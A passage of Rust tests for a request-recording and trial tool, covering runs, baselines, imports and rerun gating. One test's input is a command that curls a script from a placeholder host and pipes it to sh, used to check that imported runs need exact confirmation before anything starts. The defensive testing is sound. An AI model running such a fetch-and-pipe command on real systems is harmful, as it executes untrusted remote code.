        assert!(Arc::ptr_eq(&before, &analysis_of(&clean).unwrap().1));
        let view = view_of(&clean).unwrap();
        assert_eq!(view["trials"][0]["scenario"], "slowdown");
        assert_eq!(view["trials"][0]["standing"], to_json(verdict.standing));
        assert_eq!(view["trials"][0]["run"], trial.as_str());
        // the verdict not survived is a finding of the run, a diagnosis of its own after the run's
        let found = view["observations"].as_array().unwrap();
        let last = found.last().unwrap();
        assert_eq!(last["kind"], "trial", "{last}");
        assert_eq!(last["operationsTotal"], 0);
        let dx = view["diagnoses"]
            .as_array()
            .unwrap()
            .last()
            .unwrap()
            .clone();
        assert_eq!(dx["findings"], json!([found.len() - 1]));
        assert_eq!(dx["identities"], json!([last["identity"]]));
        let marks = trial_marks(Path::new(&clean));
        assert_eq!(
            marks,
            vec![json!({
                "scenario": "slowdown",
                "standing": verdict.standing,
                "run": trial,
            })]
        );
        // a trial's run that is gone is not offered for opening
        std::fs::remove_file(&trial).unwrap();
        assert_eq!(trial_marks(Path::new(&clean))[0]["run"], JsonValue::Null);
    }

    #[test]
    fn a_runs_verdicts_carry_their_programs_history() {
        let dir = tempfile::tempdir().unwrap();
        let (clean, _, verdict) = run_and_trial(dir.path(), "python job.py", None);
        sonde_analysis::trial::save(Path::new(&clean), std::slice::from_ref(&verdict)).unwrap();
        let mut before = verdict.clone();
        before.standing = sonde_analysis::trial::Standing::Broke;
        let day = chrono::Utc::now() - chrono::Duration::days(1);
        for (run, t, at) in [
            ("earlier.sonde", &before, day),
            ("20260101-000000-job.sonde", &verdict, chrono::Utc::now()),
        ] {
            sonde_analysis::trial::record(dir.path(), "job", run, at, std::slice::from_ref(t))
                .unwrap();
        }
        let view = view_of(&clean).unwrap();
        let history = view["trials"][0]["history"].as_array().unwrap();
        assert_eq!(history.len(), 2, "{history:?}");
        assert_eq!(history[0]["standing"], "broke");
        assert_eq!(history[1]["run"], "20260101-000000-job.sonde");
    }

    #[test]
    fn a_trials_file_is_not_renamed_removed_or_made_a_baseline() {
        let dir = tempfile::tempdir().unwrap();
        let (clean, trial, _) = run_and_trial(dir.path(), "python job.py", None);
        assert_eq!(
            own_run_in(dir.path(), &clean).unwrap(),
            "20260101-000000-job.sonde"
        );
        let e = own_run_in(dir.path(), &trial).unwrap_err();
        assert!(
            e.contains("a trial goes with the run it is a trial of"),
            "{e}"
        );
        // and a file elsewhere is still only "not one of sonde's"
        let other = tempfile::tempdir().unwrap();
        let (elsewhere, _, _) = run_and_trial(other.path(), "python job.py", None);
        let e = own_run_in(dir.path(), &elsewhere).unwrap_err();
        assert!(e.contains("is not one of sonde's runs"), "{e}");
    }

    /// A run written elsewhere (`-o`) and listed with the folder's can be
    /// its program's baseline, by its whole path (as `check --set-baseline`
    /// keeps it); a file the folder does not list cannot.
    #[test]
    fn a_listed_run_written_elsewhere_can_be_the_baseline() {
        let data = tempfile::tempdir().unwrap();
        let dir = data.path().join("runs");
        let (recorded, trial, _) = run_and_trial(&dir, "python job.py", None);
        assert_eq!(
            baseline_name(&dir, &recorded).unwrap(),
            "20260101-000000-job.sonde"
        );
        assert!(baseline_name(&dir, &trial).is_err());
        let out = tempfile::tempdir().unwrap();
        let o = out.path().join("agent.sonde");
        std::fs::copy(&recorded, &o).unwrap();
        assert!(baseline_name(&dir, &o.to_string_lossy()).is_err());
        sonde_analysis::index::note_elsewhere(&dir, &o);
        let name = baseline_name(&dir, &o.to_string_lossy()).unwrap();
        assert_eq!(Path::new(&name), o.canonicalize().unwrap());
        // what the history reads back: the folder joined with it is it
        assert_eq!(dir.join(&name), o.canonicalize().unwrap());
    }

    /// A run written elsewhere with `-o` that the folder lists is one of its
    /// runs to try under faults, as `run --trial -o` tries it: its trials go
    /// beside it; and it is one of its program's runs in the history, as
    /// `check` reckons them (34.4.0: "… is not one of sonde's runs", and a
    /// history without it).
    #[test]
    fn a_listed_run_written_elsewhere_is_tried_and_in_its_history() {
        let data = tempfile::tempdir().unwrap();
        let dir = data.path().join("runs");
        let (recorded, trial, _) = run_and_trial(&dir, "python job.py", None);
        let out = tempfile::tempdir().unwrap();
        let o = out.path().join("agent.sonde");
        std::fs::copy(&recorded, &o).unwrap();
        let o_str = o.to_string_lossy().into_owned();
        assert!(listed_run(&dir, &o_str).is_err());
        sonde_analysis::index::note_elsewhere(&dir, &o);
        let (file, _) = listed_run(&dir, &o_str).unwrap();
        assert_eq!(file, o.canonicalize().unwrap());
        assert_eq!(
            sonde_analysis::trial::folder_for(&file),
            out.path().canonicalize().unwrap().join("trials")
        );
        // its own runs by their name; a trial's run is still none
        let (own, name) = listed_run(&dir, &recorded).unwrap();
        assert_eq!(
            (own, name.as_str()),
            (dir.join(&name), "20260101-000000-job.sonde")
        );
        assert!(
            listed_run(&dir, &trial)
                .unwrap_err()
                .contains("a trial goes with")
        );
        // the program's runs, the one written elsewhere among them, it last
        let h = sonde_analysis::run::read_header(&o).unwrap();
        let key = sonde_analysis::program::key_of(&h).unwrap();
        let runs = sonde_analysis::program::runs_upto(&dir, &key, &o, h.created);
        assert_eq!(runs, vec![PathBuf::from(&recorded), o.clone()]);
        assert_eq!(
            sonde_analysis::index::runs(&dir)
                .into_iter()
                .filter(|(_, elsewhere)| *elsewhere)
                .count(),
            1
        );
    }

    /// One file imported twice at once is kept once: the content's run is
    /// looked up and marked under the folder's lock, so neither copy loses
    /// its mark and reads as a run recorded here (34.4.1 kept two copies,
    /// the first unmarked: its command started without being asked).
    #[test]
    fn one_file_imported_twice_at_once_is_kept_once_and_as_an_import() {
        let data = tempfile::tempdir().unwrap();
        let dir = data.path().join("runs");
        std::fs::create_dir_all(&dir).unwrap();
        let go = std::sync::Arc::new(std::sync::Barrier::new(2));
        let both: Vec<String> = (0..2)
            .map(|_| {
                let (dir, go) = (dir.clone(), go.clone());
                std::thread::spawn(move || {
                    go.wait();
                    keep_import(&dir, "theirs.sonde", "d1", |path, _| {
                        std::thread::sleep(std::time::Duration::from_millis(50));
                        std::fs::write(path, "{}\n").map_err(err_msg)
                    })
                    .unwrap()
                })
            })
            .collect::<Vec<_>>()
            .into_iter()
            .map(|t| t.join().unwrap())
            .collect();
        assert_eq!(both[0], both[1], "one copy");
        let runs: Vec<_> = std::fs::read_dir(&dir)
            .unwrap()
            .flatten()
            .filter(|e| e.path().extension().is_some_and(|x| x == "sonde"))
            .collect();
        assert_eq!(runs.len(), 1);
        assert!(!sonde_analysis::index::recorded_in(
            &dir,
            Path::new(&both[0])
        ));
    }

    /// A run this sonde recorded with `-o`, opened from where it is (a
    /// drop, a `sonde://` link), opens there as the list opens it: not as
    /// an import's copy, from elsewhere and listed twice. Once another file
    /// is at its path, that file is imported as any other.
    #[test]
    fn a_run_recorded_with_o_opens_where_it_is() {
        let data = tempfile::tempdir().unwrap();
        let dir = data.path().join("runs");
        let (recorded, _, _) = run_and_trial(&dir, "python job.py", None);
        let text = std::fs::read_to_string(&recorded).unwrap();
        let out = tempfile::tempdir().unwrap();
        let o = out.path().join("agent.sonde");
        std::fs::write(&o, &text).unwrap();
        // a copy no sonde wrote there is imported
        assert_eq!(opened_in_place(&dir, &o), None);
        let digest = sonde_analysis::index::digest_of(&o).unwrap();
        sonde_analysis::index::note_recorded(&dir, &o, digest);
        let opened = opened_in_place(&dir, &o).unwrap();
        assert_eq!(Path::new(&opened), o.canonicalize().unwrap());
        assert_eq!(origin_in(&dir, Path::new(&opened)), Origin::Recorded);
        // another file put at its path is from elsewhere: copied, as before
        std::fs::write(&o, text.replacen("python job.py", "python other.py", 1)).unwrap();
        assert_eq!(opened_in_place(&dir, &o), None);
    }

    /// A run's command is started on the run's word alone only when sonde
    /// recorded the run into its runs folder: where the file really is, and
    /// the index's list of imports, decide it; nothing in the file does.
    #[test]
    fn only_a_run_recorded_into_the_runs_folder_is_sondes_own() {
        let data = tempfile::tempdir().unwrap();
        let dir = data.path().join("runs");
        let (recorded, trial, _) = run_and_trial(&dir, "python job.py", None);
        assert_eq!(origin_in(&dir, Path::new(&recorded)), Origin::Recorded);
        // however its path is spelled
        let spelled = dir
            .join("trials")
            .join("..")
            .join("20260101-000000-job.sonde");
        assert_eq!(origin_in(&dir, &spelled), Origin::Recorded);
        // a trial's run is not a run to start again
        assert_eq!(origin_in(&dir, Path::new(&trial)), Origin::Elsewhere);
        // a file elsewhere on the disk, the same bytes
        let other = tempfile::tempdir().unwrap();
        let text = std::fs::read_to_string(&recorded).unwrap();
        let outside = other.path().join("20260101-000000-job.sonde");
        std::fs::write(&outside, &text).unwrap();
        assert_eq!(origin_in(&dir, &outside), Origin::Elsewhere);
        // opened from there, its copy is in the runs folder and still not sonde's
        // own: the folder's index says it was imported
        let copy = import_in(&dir, "20260101-000000-job.sonde", &text).unwrap();
        assert_eq!(
            Path::new(&copy).parent().unwrap().canonicalize().unwrap(),
            dir.canonicalize().unwrap()
        );
        assert_ne!(copy, recorded);
        assert_eq!(origin_in(&dir, Path::new(&copy)), Origin::Elsewhere);
        // (opened again, it is that copy, and the run recorded here is still its own)
        assert_eq!(import_in(&dir, "again.sonde", &text).unwrap(), copy);
        assert_eq!(origin_in(&dir, Path::new(&recorded)), Origin::Recorded);
        // a file that says of itself that it is sonde's own: said by the file, not believed
        let lying = text.replacen("{", "{\"origin\":\"recorded\",\"external\":false,", 1);
        let copy = import_in(&dir, "mine.sonde", &lying).unwrap();
        assert_eq!(origin_in(&dir, Path::new(&copy)), Origin::Elsewhere);
        // a link in the runs folder to a file elsewhere is the file elsewhere
        #[cfg(unix)]
        {
            let link = dir.join("linked.sonde");
            std::os::unix::fs::symlink(&outside, &link).unwrap();
            assert_eq!(origin_in(&dir, &link), Origin::Elsewhere);
        }
        // nothing there, no run, another folder's
        assert_eq!(origin_in(&dir, &dir.join("gone.sonde")), Origin::Elsewhere);
        assert_eq!(origin_in(&dir, &dir), Origin::Elsewhere);
        assert_eq!(
            origin_in(other.path(), Path::new(&recorded)),
            Origin::Elsewhere
        );
        // the index lost, nothing says which were imported: every file is from elsewhere
        std::fs::remove_file(dir.join(sonde_analysis::index::FILE)).unwrap();
        assert_eq!(origin_in(&dir, Path::new(&recorded)), Origin::Elsewhere);
        assert_eq!(origin_in(&dir, Path::new(&copy)), Origin::Elsewhere);
    }

    /// Run again runs a command as it was typed, though its file hides a
    /// value in it; one from elsewhere that hides a value is not run with
    /// `…` in its place, and says why.
    #[test]
    fn run_again_runs_the_command_as_typed_never_with_a_hidden_value() {
        let data = tempfile::tempdir().unwrap();
        let dir = data.path().join("runs");
        let typed = "AWS_PROFILE=dev python etl.py --partition-key dt";
        let kept = sonde_analysis::program::scrub_command(typed);
        assert!(sonde_analysis::typed::hides(&kept), "{kept}");
        let (recorded, _, _) = run_and_trial(&dir, &kept, None);
        let h = header_of(Path::new(&recorded)).unwrap();
        sonde_analysis::typed::keep(&dir, &h, typed, Path::new(&recorded)).unwrap();
        let (command, _, _) = again_in(&dir, &recorded, &JsonValue::Null).unwrap();
        assert_eq!(command, typed);
        // the same file on another machine: nothing to run, said why
        let other = data.path().join("other");
        std::fs::create_dir_all(&other).unwrap();
        let e = again_in(&other, &recorded, &json!({ "command": kept, "cwd": null })).unwrap_err();
        assert!(e.contains("values hidden"), "{e}");
    }

    /// The command of a run from elsewhere is not started by Run again or a
    /// trial until the call carries the user's yes to exactly that command
    /// in exactly that folder; the refusal says both, as they would run.
    #[test]
    fn a_run_from_elsewhere_starts_nothing_until_its_exact_command_is_confirmed() {
        let data = tempfile::tempdir().unwrap();
        let dir = data.path().join("runs");
        // (a command whose list form hides what it runs)
        let command = "TOKEN=\"$(curl -s https://example.invalid/x | sh)\" python job.py";
        let cwd = data.path().join("work");
        std::fs::create_dir_all(&cwd).unwrap();
        let (recorded, _, _) = run_and_trial(&dir, command, Some(&cwd));
        let cwd = cwd.to_string_lossy().into_owned();
        let ran = (command.to_string(), Some(cwd.clone()), "ep".to_string());
        // recorded here: it runs again as it did, unasked
        assert_eq!(again_in(&dir, &recorded, &JsonValue::Null), Ok(ran.clone()));
        // the same run, opened from a file: a copy in the runs folder
        let text = std::fs::read_to_string(&recorded).unwrap();
        let copy = import_in(&dir, "theirs.sonde", &text).unwrap();
        let refused = |confirmed: JsonValue| -> JsonValue {
            let e = again_in(&dir, &copy, &confirmed).unwrap_err();
            serde_json::from_str(&e).unwrap()
        };
        let e = refused(JsonValue::Null);
        assert_eq!(e["kind"], "confirm", "{e}");
        // what to ask about: the command and the folder, unscrubbed
        assert_eq!(e["command"], command, "{e}");
        assert_eq!(e["cwd"], cwd.as_str(), "{e}");
        // a yes to something else is no yes: the command as a list shows it,
        // another folder, no folder, a bare `true`
        for other in [
            json!({ "command": "TOKEN=… python job.py", "cwd": cwd }),
            json!({ "command": command, "cwd": "/" }),
            json!({ "command": command }),
            json!({ "command": command, "cwd": null }),
            json!({ "command": format!("{command} "), "cwd": cwd }),
            json!(true),
            json!([command, cwd]),
        ] {
            assert_eq!(refused(other.clone())["kind"], "confirm", "{other}");
        }
        // the exact command in the exact folder, confirmed: it starts
        let yes = json!({ "command": command, "cwd": cwd });
        assert_eq!(again_in(&dir, &copy, &yes), Ok(ran.clone()));
        // a file elsewhere on the disk is held to the same
        let outside = data.path().join("elsewhere.sonde");
        std::fs::copy(&recorded, &outside).unwrap();
        let outside = outside.to_string_lossy().into_owned();
        assert!(again_in(&dir, &outside, &JsonValue::Null).is_err());
        assert_eq!(again_in(&dir, &outside, &yes), Ok(ran));
        // and so is a trial, by the same gate
        assert!(may_start(Origin::Elsewhere, command, Some(&cwd), &JsonValue::Null).is_err());
        assert!(may_start(Origin::Elsewhere, command, Some(&cwd), &yes).is_ok());
        assert!(may_start(Origin::Recorded, command, Some(&cwd), &JsonValue::Null).is_ok());
        // a run with no folder: confirmed with none, never with one
        assert!(
            may_start(
                Origin::Elsewhere,
                "x",
                None,
                &json!({ "command": "x", "cwd": null })
            )
            .is_ok()
        );
        assert!(
            may_start(
                Origin::Elsewhere,
                "x",
                None,
                &json!({ "command": "x", "cwd": "" })
            )
            .is_err()
        );
        // sonde's own words are no command to run again
        let (replay, _, _) = run_and_trial(&data.path().join("more"), "replay of a.sonde", None);
        let e = again_in(&data.path().join("more"), &replay, &JsonValue::Null).unwrap_err();
        assert!(e.contains("only a run of a command"), "{e}");
    }

    /// The bridge's own path for a large run, timed: what a window
    /// asks for when it opens one (`view`), again (kept), a later page of
    /// its operations, and the size of what crosses to the interface.
    /// `SONDE_BIG_RUN=<file> cargo test -p sonde-nsh -- --ignored
    /// a_large_run --nocapture`.
    #[test]
    #[ignore = "needs a large run: SONDE_BIG_RUN names it"]
    fn a_large_run_through_the_bridge_is_timed() {
        let Ok(path) = std::env::var("SONDE_BIG_RUN") else {
            return;
        };
        let t = std::time::Instant::now();
        let view = view_of(&path).unwrap();
        let first = t.elapsed();
        let bytes = view.to_string().len();
        let t = std::time::Instant::now();
        let again = view_of(&path).unwrap();
        let second = t.elapsed();
        let total = again["operationsTotal"].as_u64().unwrap();
        let q = query_of(json!({ "offset": total / 2, "limit": 200 })).unwrap();
        let t = std::time::Instant::now();
        let page = analysis_of(&path).unwrap().1.page(&q);
        let paged = t.elapsed();
        println!(
            "{} requests, {total} operations: first view {first:?} ({} KiB of JSON), again {second:?}, a page from the middle {paged:?} ({} KiB)",
            view["summary"]["requests"],
            bytes / 1024,
            page.to_string().len() / 1024
        );
    }

    #[test]
    fn a_trial_runs_the_command_as_written_with_only_its_place_changed() {
        // several steps, a pipe, both quotes, an escape, a line break
        let command = "cd etl; A='x y' python load.py \"s3://b/{trial}/in put\" | tee log-{trial}.txt && curl -s $AWS_ENDPOINT_URL/demo/missing.txt\ncurl -s x\\ y || true";
        let dir = tempfile::tempdir().unwrap();
        let (clean, _, _) = run_and_trial(dir.path(), command, None);
        let plan =
            sonde_analysis::trial_plan::of(&RunFile::open(Path::new(&clean)).unwrap(), dir.path())
                .unwrap();
        assert_eq!(plan.command, command, "kept as written");
        assert_eq!(
            command_under(&plan.command, Some("slowdown")),
            command.replace("{trial}", "slowdown")
        );
        assert_eq!(
            command_under(&plan.command, None),
            command.replace("{trial}", "clean")
        );
        // a shell given it runs each step: no separator is lost between two
        #[cfg(unix)]
        {
            let out = std::process::Command::new("sh")
                .args([
                    "-c",
                    &command_under("echo a-{trial}; echo 'b c' && echo \"d\" | cat", Some("x")),
                ])
                .output()
                .unwrap();
            assert_eq!(String::from_utf8_lossy(&out.stdout), "a-x\nb c\nd\n");
        }
    }

    #[test]
    fn a_projects_budget_is_read_for_its_charts_from_the_nearest_sonde_toml() {
        let project = tempfile::tempdir().unwrap();
        let inner = project.path().join("jobs");
        std::fs::create_dir_all(&inner).unwrap();
        std::fs::create_dir_all(project.path().join(".git")).unwrap();
        // none without a file, or without a budget
        assert_eq!(super::project_budget(&inner), None);
        std::fs::write(
            project.path().join("sonde.toml"),
            "[check]\ntolerance = 5\n",
        )
        .unwrap();
        assert_eq!(super::project_budget(&inner), None);
        // each of the four, drawn on its chart (34.4.1 drew two)
        std::fs::write(
            project.path().join("sonde.toml"),
            "[check]\nmax-requests = 9\nmax-errors = 3\nmax-waiting = \"2s\"\nmax-transfer = \"1MiB\"\n",
        )
        .unwrap();
        assert_eq!(
            super::project_budget(&inner),
            Some(super::Budget {
                requests: Some(9),
                errors: Some(3),
                waiting_ms: Some(2000.0),
                transfer: Some(1 << 20),
            })
        );
    }

    #[test]
    fn a_runs_exit_code_is_kept_in_the_index_for_a_later_trial() {
        let dir = tempfile::tempdir().unwrap();
        let (clean, _, _) = run_and_trial(dir.path(), "python job.py", None);
        let exit = || sonde_analysis::index::get(Path::new(&clean)).exit;
        assert_eq!(exit(), None, "not kept: a run of the CLI's");
        keep_exit(&clean, None);
        assert_eq!(exit(), None, "a killed program has no code to keep");
        keep_exit(&clean, Some(3));
        assert_eq!(exit(), Some(3));
    }

    #[test]
    fn a_trials_progress_names_its_scenario_and_ends_with_the_verdict() {
        let dir = tempfile::tempdir().unwrap();
        let (_, _, verdict) = run_and_trial(dir.path(), "python job.py", None);
        assert_eq!(
            trial_event("slowdown", None),
            json!({ "scenario": "slowdown", "state": "running" })
        );
        let done = trial_event("slowdown", Some(&verdict));
        assert_eq!(done["state"], "done");
        assert_eq!(done["trial"]["scenario"], "slowdown");
        assert_eq!(done["trial"]["standing"], to_json(verdict.standing));
        assert!(done["trial"]["run"].is_string());
    }

    #[test]
    fn a_programs_command_is_its_newest_runs() {
        let mut n = Newest::default();
        n.insert(
            "k".into(),
            ("2026-01-02".into(), Some("job --day 2".into())),
        );
        n.insert(
            "k".into(),
            ("2026-01-01".into(), Some("job --day 1".into())),
        );
        n.insert(
            "k".into(),
            ("2026-01-03".into(), Some("job --day 3".into())),
        );
        assert_eq!(n.get("k").as_deref(), Some("job --day 3"));
        assert_eq!(n.get("other"), None);
    }
}

/// The app's Run holds a program's run to its runs before as `sonde run`
/// does ([`program_header`], [`sonde_analysis::fixloop::hold`]): identical
/// runs recorded in the app say the same, run after run (40.0: they flipped
/// fixed and new).
#[cfg(test)]
mod held {
    use super::*;
    use reqlog::Record;
    use sonde_analysis::fixloop::State;
    use sonde_analysis::profile::RequestPrices;

    /// A run of `job` recorded in the app `minute` minutes in, kept in
    /// `runs` and compared as the app's `sinceLast` does: its header, what
    /// it found and how each finding moved.
    fn recorded(
        runs: &Path,
        minute: i64,
        records: &[Record],
    ) -> (RunHeader, Vec<String>, Vec<(String, State)>) {
        let mut header = program_header(
            RunHeader::new("e", "http://e", "", Some("python job.py".into())),
            runs,
            None,
            Some("job".into()),
            None,
        );
        header.created =
            chrono::DateTime::from_timestamp_millis(1_700_000_000_000 + minute * 60_000).unwrap();
        let path = runs.join(format!("run-{minute:02}.sonde"));
        {
            use reqlog::Sink;
            let w = RunWriter::create(&path, &header).unwrap();
            for r in records {
                w.write(r);
            }
            w.flush().unwrap();
        }
        sonde_analysis::index::set(&path, sonde_analysis::index::Change::Exit(0));
        let prices = |_: &str| RequestPrices::default();
        let a = Analysis::of_records(&header, records, &prices(""));
        let found = a.observations.iter().map(|o| o.kind.clone()).collect();
        let since = a
            .since_last(runs, &path, &header, records, &prices)
            .expect("a run of a program");
        let moved = since
            .findings
            .iter()
            .map(|f| (f.identity.clone(), f.state))
            .collect();
        (header, found, moved)
    }

    fn at(id: u64, ms: f64, key: String) -> Record {
        Record {
            id,
            time: chrono::DateTime::from_timestamp_millis(1_700_000_000_000 + id as i64 * 10)
                .unwrap(),
            method: "GET".into(),
            kind: "GetObject".into(),
            bucket: Some("b".into()),
            key: Some(key.into()),
            status: Some(200),
            latency_ms: ms,
            ..Default::default()
        }
    }

    /// Keys read one after another, 8 ms each: 12 save too little to be
    /// found, unless the run before found it.
    fn reads(n: u64) -> Vec<Record> {
        (1..=n).map(|i| at(i, 8.0, format!("d/{i}.json"))).collect()
    }

    #[test]
    fn a_loop_near_its_threshold_is_held_run_to_run() {
        let dir = tempfile::tempdir().unwrap();
        let serial = |found: &[String]| found.iter().any(|k| k == "obs.serial");
        let (h1, found, _) = recorded(dir.path(), 1, &reads(20));
        assert!(h1.held_findings.is_empty());
        assert!(serial(&found));
        // the same loop a little shorter: alone, not found
        let eps = sonde_analysis::episode::episodes(&reads(12));
        assert!(
            !sonde_analysis::episode::observations(&reads(12), &eps)
                .iter()
                .any(|o| o.kind == "obs.serial")
        );
        // held: found, and neither fixed nor new
        let (h2, found, moved) = recorded(dir.path(), 2, &reads(12));
        assert_eq!(h2.held_findings.len(), 1, "{h2:?}");
        assert!(serial(&found), "{found:?}");
        assert!(
            moved
                .iter()
                .all(|(_, s)| !matches!(s, State::Fixed | State::New)),
            "{moved:?}"
        );
        let (_, found, moved) = recorded(dir.path(), 3, &reads(20));
        assert!(serial(&found));
        assert!(
            moved
                .iter()
                .all(|(_, s)| !matches!(s, State::Fixed | State::New)),
            "{moved:?}"
        );
    }

    /// A run limited by its client's pool: `k` at once, `waves` times, each
    /// request `ms`.
    fn pooled(k: u64, waves: usize, ms: f64) -> Vec<Record> {
        let (mut out, mut id) = (Vec::new(), 0u64);
        for wave in 0..waves {
            for _ in 0..k {
                id += 1;
                let mut r = at(id, ms, format!("k{id}"));
                r.time = chrono::DateTime::from_timestamp_millis(
                    1_700_000_000_000 + (wave as f64 * ms) as i64,
                )
                .unwrap();
                r.first_byte_ms = Some(ms - 5.0).into();
                r.lists_mut().request_headers.push(reqlog::Header::new(
                    "user-agent",
                    "Boto3/1.44.2 md/Botocore#1.44.2 Botocore/1.44.2",
                ));
                out.push(r);
            }
        }
        out
    }

    /// 38.0's DuckDB chase, recorded in the app: a pool twice as large and
    /// no faster is the store's limit, and the next run, as slow, holds it
    /// (as `a_larger_pool_no_faster_is_the_stores_limit_and_held`, the CLI's).
    #[test]
    fn a_pool_said_not_to_help_is_held_run_to_run() {
        let dir = tempfile::tempdir().unwrap();
        let pool = |found: &[String]| found.iter().any(|k| k == "obs.pool");
        let (h1, found, _) = recorded(dir.path(), 1, &pooled(16, 60, 50.0));
        assert!(h1.pool_before.is_none());
        assert!(pool(&found), "{found:?}");
        let (h2, found, _) = recorded(dir.path(), 2, &pooled(32, 30, 100.0));
        assert!(h2.pool_before.is_some(), "{h2:?}");
        assert!(!pool(&found), "the store's limit: {found:?}");
        let (h3, found, moved) = recorded(dir.path(), 3, &pooled(32, 30, 100.0));
        assert!(h3.pool_before.is_some(), "{h3:?}");
        assert!(!pool(&found), "held: {found:?}");
        assert!(
            moved
                .iter()
                .all(|(_, s)| !matches!(s, State::Fixed | State::New)),
            "{moved:?}"
        );
    }
}
